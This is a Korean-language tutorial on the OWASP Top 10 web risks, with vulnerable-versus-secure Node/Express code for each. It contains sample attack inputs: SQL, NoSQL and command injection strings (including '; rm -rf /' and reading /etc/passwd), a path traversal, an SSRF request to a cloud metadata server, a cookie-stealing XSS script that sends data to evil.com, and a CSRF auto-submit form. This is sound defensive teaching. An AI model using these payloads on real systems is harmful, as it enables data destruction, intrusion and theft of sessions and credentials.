# OWASP Top 10 (2021/2025)

OWASP(Open Web Application Security Project)는 웹 애플리케이션 보안의 가장 중요한 10가지 위험을 발표합니다.

```
OWASP Top 10 - 2021

A01: 접근 제어 오류 (Broken Access Control)     <<<< 가장 흔한 취약점
A02: 암호화 실패 (Cryptographic Failures)
A03: 인젝션 (Injection)
A04: 안전하지 않은 설계 (Insecure Design)
A05: 보안 설정 오류 (Security Misconfiguration)
A06: 취약하고 오래된 컴포넌트 (Vulnerable Components)
A07: 인증/식별 오류 (Identification/Auth Failures)
A08: 소프트웨어/데이터 무결성 오류 (Integrity Failures)
A09: 보안 로깅/모니터링 오류 (Logging/Monitoring Failures)
A10: SSRF (Server-Side Request Forgery)
```

---

## A01: 접근 제어 오류 (Broken Access Control)

### 공격 원리

```
[IDOR - Insecure Direct Object Reference 예시]

정상 요청:
GET /api/users/123/profile  (내 프로필)

공격자의 요청:
GET /api/users/124/profile  (남의 프로필 - 숫자만 바꿈!)
-> 서버가 소유권 검사 없이 데이터 반환
```

### 주요 취약점 유형

```
접근 제어 오류 유형
+--------------------+-------------------------------------------+
| 유형               | 설명                                      |
+--------------------+-------------------------------------------+
| IDOR               | 객체 참조를 조작해 타인 데이터 접근       |
| 수직 권한 상승     | 일반 유저가 관리자 기능 접근              |
| 수평 권한 상승     | 동일 레벨의 타 사용자 데이터 접근         |
| 경로 탐색          | ../../../etc/passwd 같은 경로 조작        |
| URL 강제 탐색      | 인증 없이 admin 페이지 직접 URL 접근      |
+--------------------+-------------------------------------------+
```

### 방어 방법

```javascript
// 취약한 코드 - 소유권 검사 없음
app.get('/api/orders/:orderId', async (req, res) => {
  const order = await Order.findById(req.params.orderId);
  res.json(order); // 누구든 모든 주문 조회 가능!
});

// 안전한 코드 - 소유권 검사 포함
app.get('/api/orders/:orderId', authenticate, async (req, res) => {
  const order = await Order.findById(req.params.orderId);

  // 핵심: 요청자가 이 주문의 소유자인지 확인
  if (!order || order.userId !== req.user.id) {
    return res.status(403).json({ error: 'Forbidden' });
  }

  res.json(order);
});
```

---

## A02: 암호화 실패 (Cryptographic Failures)

### 공격 원리

민감한 데이터가 평문으로 전송되거나 약한 암호화로 보호될 때 발생

```
[평문 전송 시나리오]

사용자 --[HTTP]--> 서버
         password=1234

공격자 (MITM)
    |
    +--- 패킷 캡처 ---> password=1234 획득!

[올바른 전송]

사용자 --[HTTPS/TLS]--> 서버
         암호화된 데이터

공격자 (MITM)
    |
    +--- 패킷 캡처 ---> a3f8#$...해독 불가!
```

### 취약한 패턴 vs 안전한 패턴

```javascript
// 취약: MD5로 비밀번호 해싱 (빠르고 깨지기 쉬움)
const hash = crypto.createHash('md5').update(password).digest('hex');

// 취약: 솔트(Salt) 없는 SHA-1
const hash = crypto.createHash('sha1').update(password).digest('hex');

// 안전: bcrypt (느린 해시 + 솔트 자동 생성)
const bcrypt = require('bcrypt');
const saltRounds = 12; // 비용 계수 (높을수록 느리고 안전)
const hash = await bcrypt.hash(password, saltRounds);

// 안전: argon2 (2015 Password Hashing Competition 우승)
const argon2 = require('argon2');
const hash = await argon2.hash(password);
```

### 체크리스트

```
암호화 실패 방지 체크리스트
[ ] 모든 민감 데이터 식별 (PII, 금융정보, 자격증명)
[ ] 불필요한 민감 데이터 저장 금지
[ ] 저장 데이터 암호화 (AES-256)
[ ] 전송 데이터 TLS 1.2+ 적용
[ ] 약한 알고리즘 사용 금지 (MD5, SHA-1, DES)
[ ] 비밀번호 bcrypt/argon2/scrypt로 해싱
[ ] HTTP Strict Transport Security (HSTS) 설정
```

---

## A03: 인젝션 (Injection)

### SQL Injection

```
[SQL Injection 공격 원리]

로그인 폼:
Username: admin' --
Password: (아무거나)

생성되는 쿼리:
SELECT * FROM users
WHERE username = 'admin' --' AND password = '아무거나'
                          ^
                          -- 이후는 주석 처리됨!
-> admin으로 로그인 성공
```

**취약한 코드 vs 안전한 코드**:

```javascript
// 취약: 문자열 직접 연결 (절대 금지!)
const query = `SELECT * FROM users WHERE id = ${req.body.id}`;

// 안전: 파라미터화 쿼리 (Parameterized Query)
const query = 'SELECT * FROM users WHERE id = ?';
db.execute(query, [req.body.id]);

// 안전: ORM 사용 (Sequelize, TypeORM 등)
const user = await User.findByPk(req.body.id);
```

### Command Injection

```
[OS Command Injection]

취약한 코드:
const filename = req.query.file;
exec(`cat /uploads/${filename}`);

악의적 입력:
file = ; rm -rf /  또는
file = ; cat /etc/passwd

생성되는 명령:
cat /uploads/; rm -rf /   <- 시스템 파괴!
```

```javascript
// 안전: 입력값 검증 + 화이트리스트
const allowedFiles = ['report.pdf', 'invoice.pdf'];
if (!allowedFiles.includes(req.query.file)) {
  return res.status(400).json({ error: 'Invalid file' });
}
```

### NoSQL Injection

```javascript
// MongoDB Injection
// 악의적 요청 body:
// { "username": { "$gt": "" }, "password": { "$gt": "" } }

// 취약한 코드:
const user = await User.findOne({
  username: req.body.username, // 객체가 그대로 전달됨!
  password: req.body.password
});

// 안전한 코드: 타입 검증
const { username, password } = req.body;
if (typeof username !== 'string' || typeof password !== 'string') {
  return res.status(400).json({ error: 'Invalid input' });
}
```

---

## A04: 안전하지 않은 설계 (Insecure Design)

### 개념

코드 결함이 아닌 **설계 단계**에서의 보안 결함. 개발 후 패치로는 해결이 어렵습니다.

```
[설계 결함 예시: 비밀번호 재설정]

취약한 설계:
사용자 -> "내 생일이 언제입니까?" -> 맞추면 비밀번호 재설정
         소셜미디어에서 생일 확인 후 공격 가능!

안전한 설계:
사용자 -> 등록된 이메일로 일회성 토큰 전송
       -> 토큰 15분 내 사용 시만 유효
       -> 토큰 사용 후 즉시 무효화
```

### Threat Modeling (위협 모델링)

```
[STRIDE를 이용한 위협 모델링 프로세스]

1. 시스템 다이어그램 작성
   [사용자] -> [API] -> [DB]

2. 각 컴포넌트에 STRIDE 적용
   API 서버:
   - Spoofing: JWT 위조 가능?
   - Tampering: 요청 변조 가능?
   - Repudiation: 행위 로그 있음?
   - Info Disclosure: 에러 메시지에 정보 유출?
   - DoS: Rate Limiting 있음?
   - Elevation: 권한 상승 가능?

3. 위험 평가 (DREAD or CVSS)

4. 대응 방안 설계
```

---

## A05: 보안 설정 오류 (Security Misconfiguration)

### 흔한 설정 오류

```
보안 설정 오류 사례
+----------------------------+--------------------------------------+
| 오류                       | 예시                                 |
+----------------------------+--------------------------------------+
| 기본 자격증명 미변경       | admin/admin, root/root               |
| 불필요한 기능 활성화       | 디버그 모드, 샘플 페이지              |
| 과도한 에러 정보 노출      | 스택 트레이스, DB 정보 노출           |
| 보안 헤더 미설정           | X-Frame-Options, CSP 없음            |
| 클라우드 스토리지 공개     | S3 버킷 퍼블릭 설정                  |
| 불필요한 포트 개방         | 개발용 포트가 프로덕션에 노출         |
+----------------------------+--------------------------------------+
```

### 보안 헤더 설정

```javascript
// Express.js - helmet 미들웨어 사용
const helmet = require('helmet');
app.use(helmet());

// 개별 헤더 설정
app.use(helmet.contentSecurityPolicy({
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: ["'self'", "https://trusted.com"],
    imgSrc: ["'self'", "data:", "https:"],
  },
}));

// 응답 헤더 예시
/*
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Content-Security-Policy: default-src 'self'
X-XSS-Protection: 1; mode=block
*/
```

---

## A06: 취약하고 오래된 컴포넌트 (Vulnerable and Outdated Components)

### 문제

```
[공급망 공격 (Supply Chain Attack)]

공격자
  |
  v
오픈소스 라이브러리 (취약점 포함)
  |
  v
+----------+    +----------+    +----------+
| 프로젝트 A|    | 프로젝트 B|    | 프로젝트 C|
| (의존성)  |    | (의존성)  |    | (의존성)  |
+----------+    +----------+    +----------+
   모두 영향 받음!
```

### 관리 방법

```bash
# npm 취약점 확인
npm audit

# 자동 수정
npm audit fix

# 의존성 업데이트 도구 (Dependabot, Snyk)
# package.json에 정확한 버전 고정
{
  "dependencies": {
    "express": "4.18.2"  // 정확한 버전 (^4 아님)
  }
}
```

---

## A07: 인증/식별 오류 (Identification and Authentication Failures)

### 취약한 패턴

```
인증 취약점 유형
+---------------------+------------------------------------------+
| 취약점              | 설명                                     |
+---------------------+------------------------------------------+
| 자격증명 스터핑     | 유출된 ID/PW 목록으로 자동화 로그인 시도  |
| 브루트포스          | 비밀번호 무한 대입                       |
| 약한 비밀번호 허용  | "123456" 같은 비밀번호 허용             |
| 세션 고정 공격      | 로그인 전후 세션 ID 미변경              |
| 안전하지 않은 복구  | 쉬운 보안 질문, 예측 가능한 토큰        |
+---------------------+------------------------------------------+
```

### 방어 코드

```javascript
// Rate Limiting - 로그인 시도 제한
const rateLimit = require('express-rate-limit');
const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15분
  max: 5, // 최대 5회 시도
  message: '너무 많은 로그인 시도. 15분 후 다시 시도하세요.',
  standardHeaders: true,
  legacyHeaders: false,
});

app.post('/login', loginLimiter, loginHandler);

// 로그인 성공 후 세션 재생성 (세션 고정 방지)
req.session.regenerate((err) => {
  req.session.userId = user.id;
  res.redirect('/dashboard');
});
```

---

## A08: 소프트웨어 및 데이터 무결성 오류

### CI/CD 파이프라인 공격

```
[안전하지 않은 CI/CD]

개발자 코드 커밋
    |
    v
[CI/CD 파이프라인]
    |
    +-- 검증 없이 외부 스크립트 실행 <-- 공격자 개입!
    |
    v
프로덕션 배포 (악성코드 포함)
```

### 무결성 검증

```javascript
// npm 패키지 무결성 검증
// package-lock.json의 integrity 필드 (SHA-512 해시)
{
  "node_modules/express": {
    "integrity": "sha512-...",  // 패키지 무결성 해시
  }
}

// 서명 검증 예시
const crypto = require('crypto');
function verifyWebhook(payload, signature, secret) {
  const expected = crypto
    .createHmac('sha256', secret)
    .update(payload)
    .digest('hex');

  // 타이밍 공격 방지를 위해 timingSafeEqual 사용
  return crypto.timingSafeEqual(
    Buffer.from(signature),
    Buffer.from(`sha256=${expected}`)
  );
}
```

---

## A09: 보안 로깅 및 모니터링 오류

### 로깅 원칙

```
[로그에 포함할 것 vs 제외할 것]

포함 (필수):
  [timestamp] [레벨] [이벤트] [사용자ID] [IP] [결과]
  2024-01-15T10:30:00Z INFO  LOGIN_ATTEMPT user=123 ip=1.2.3.4 result=FAIL

제외 (절대 금지):
  - 비밀번호
  - 신용카드 번호
  - 토큰/API 키
  - 개인식별정보 (SSN, 주민번호)
```

```javascript
// 구조화된 보안 로깅
const logger = require('winston');

function logSecurityEvent(event) {
  logger.warn({
    type: 'SECURITY_EVENT',
    event: event.type,
    userId: event.userId,
    ip: event.ip,
    userAgent: event.userAgent,
    timestamp: new Date().toISOString(),
    // 민감 정보 제외!
  });
}

// 모니터링해야 할 이벤트
// - 반복 로그인 실패 (자격증명 스터핑 감지)
// - 비정상적인 접근 패턴
// - 권한 상승 시도
// - 대량 데이터 접근
```

---

## A10: SSRF (Server-Side Request Forgery)

### 공격 원리

```
[SSRF 공격 구조]

일반 요청:
사용자 -> [웹 서버] -> [외부 URL 가져오기] -> 결과 반환

SSRF 공격:
공격자 -> [웹 서버] -> [내부 서버 요청!]
          url=http://169.254.169.254/latest/meta-data/
                     (AWS 메타데이터 서버 - 내부 전용)
                           |
                           v
                     IAM 자격증명 탈취!
```

```
[SSRF로 접근 가능한 내부 서버들]

인터넷
  |
  v
[웹 서버] --SSRF 취약점-->  내부 네트워크
                              |
                              +-> Redis (포트 6379)
                              +-> ElasticSearch (포트 9200)
                              +-> 내부 API
                              +-> AWS 메타데이터 서버
                              +-> Kubernetes API
```

### 방어 방법

```javascript
// SSRF 방어: URL 검증
const url = require('url');
const dns = require('dns').promises;

async function validateUrl(inputUrl) {
  const parsed = new URL(inputUrl);

  // 허용된 프로토콜만 사용
  if (!['http:', 'https:'].includes(parsed.protocol)) {
    throw new Error('허용되지 않는 프로토콜');
  }

  // 내부 IP 차단
  const { address } = await dns.lookup(parsed.hostname);
  const blockedRanges = [
    '10.', '172.16.', '192.168.',
    '127.', '169.254.'
  ];

  if (blockedRanges.some(range => address.startsWith(range))) {
    throw new Error('내부 IP 접근 차단');
  }

  return inputUrl;
}

// 화이트리스트 방식 (더 안전)
const allowedDomains = ['api.trusted.com', 'cdn.example.com'];
const hostname = new URL(inputUrl).hostname;
if (!allowedDomains.includes(hostname)) {
  throw new Error('허용되지 않는 도메인');
}
```

---

## XSS (Cross-Site Scripting) - 상세

### XSS 유형

```
[XSS 3가지 유형]

1. Stored XSS (저장형)
   공격자 -> 악성 스크립트를 DB에 저장 -> 피해자가 페이지 로드 시 실행

   공격 시나리오:
   게시판에 댓글: <script>document.location='http://evil.com/steal?c='+document.cookie</script>
   피해자가 댓글 보는 순간 쿠키 탈취!

2. Reflected XSS (반사형)
   공격자 -> 악성 URL 피해자에게 전송 -> 피해자 클릭 시 서버가 스크립트 반사

   URL: https://site.com/search?q=<script>alert('XSS')</script>

3. DOM-based XSS
   서버 개입 없이 클라이언트 JavaScript가 DOM을 조작할 때 발생

   취약한 코드:
   document.innerHTML = location.hash.substring(1); // URL 해시를 직접 삽입!
```

### XSS 방어

```javascript
// 1. 출력 인코딩 (Output Encoding)
function escapeHtml(unsafe) {
  return unsafe
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#039;");
}

// React는 기본적으로 JSX에서 자동 이스케이프
// 위험: dangerouslySetInnerHTML 사용 주의!
const SafeComponent = ({ userInput }) => (
  <div>{userInput}</div>  // 안전: 자동 이스케이프
);

// 2. CSP (Content Security Policy) 헤더
// 인라인 스크립트 차단
Content-Security-Policy: script-src 'self' https://trusted.cdn.com

// 3. HttpOnly Cookie - JS에서 쿠키 접근 차단
res.cookie('session', token, {
  httpOnly: true,  // JavaScript 접근 차단
  secure: true,    // HTTPS에서만 전송
  sameSite: 'strict' // CSRF 방지
});
```

---

## CSRF (Cross-Site Request Forgery) - 상세

### 공격 원리

```
[CSRF 공격 흐름]

1. 사용자가 은행(bank.com)에 로그인
   -> 세션 쿠키 저장됨

2. 공격자가 만든 악성 페이지 방문
   evil.com/attack.html 에 숨겨진 폼:

   <form action="https://bank.com/transfer" method="POST">
     <input name="to" value="attacker_account">
     <input name="amount" value="1000000">
   </form>
   <script>document.forms[0].submit();</script>

3. 브라우저가 bank.com으로 요청 전송
   -> 세션 쿠키가 자동으로 함께 전송!
   -> bank.com은 정상 요청으로 착각

4. 돈이 공격자 계좌로 이체됨!
```

### CSRF 방어

```javascript
// 1. CSRF 토큰 방식
const csrf = require('csurf');
app.use(csrf({ cookie: true }));

// 폼에 CSRF 토큰 포함
app.get('/transfer', (req, res) => {
  res.render('transfer', { csrfToken: req.csrfToken() });
});

// HTML: <input type="hidden" name="_csrf" value="<%= csrfToken %>">

// 2. SameSite Cookie (권장)
res.cookie('session', token, {
  sameSite: 'strict', // 다른 사이트에서 요청 시 쿠키 전송 안 함
  // 또는 'lax' - GET 요청은 허용, POST 등은 차단
});

// 3. Origin/Referer 헤더 검증
app.use((req, res, next) => {
  const origin = req.headers.origin || req.headers.referer;
  if (req.method !== 'GET' && !origin?.startsWith('https://mysite.com')) {
    return res.status(403).json({ error: 'CSRF 감지' });
  }
  next();
});
```

---

## OWASP Top 10 빠른 참조표

```
+------+---------------------------+------------------+--------------------+
| 순위 | 취약점                    | 핵심 위험        | 핵심 방어           |
+------+---------------------------+------------------+--------------------+
| A01  | 접근 제어 오류            | IDOR, 권한상승   | 소유권 검증         |
| A02  | 암호화 실패               | 데이터 유출      | TLS, 강한 해싱      |
| A03  | 인젝션                    | DB 탈취, RCE     | 파라미터화 쿼리     |
| A04  | 안전하지 않은 설계         | 설계 결함        | 위협 모델링         |
| A05  | 보안 설정 오류             | 기본값 악용      | 하드닝, 보안 헤더   |
| A06  | 취약한 컴포넌트            | 공급망 공격      | 정기 업데이트       |
| A07  | 인증 오류                 | 계정 탈취        | MFA, Rate Limit    |
| A08  | 무결성 오류               | CI/CD 공격       | 서명 검증           |
| A09  | 로깅/모니터링 오류         | 탐지 지연        | 구조화 로깅         |
| A10  | SSRF                      | 내부 서버 공격   | URL 화이트리스트    |
+------+---------------------------+------------------+--------------------+
```

## 학습 포인트

1. **OWASP Top 10은 암기보다 이해**: 각 취약점의 공격 원리를 이해하면 자연스럽게 방어법이 떠오른다.
2. **SQL Injection 방어**: 파라미터화 쿼리는 암기가 아닌 습관이 되어야 한다.
3. **XSS vs CSRF 차이**: XSS는 클라이언트 측 코드 실행, CSRF는 인증된 사용자의 요청 위조.

> 다음 학습: [인증/인가 심화](./authentication.md)
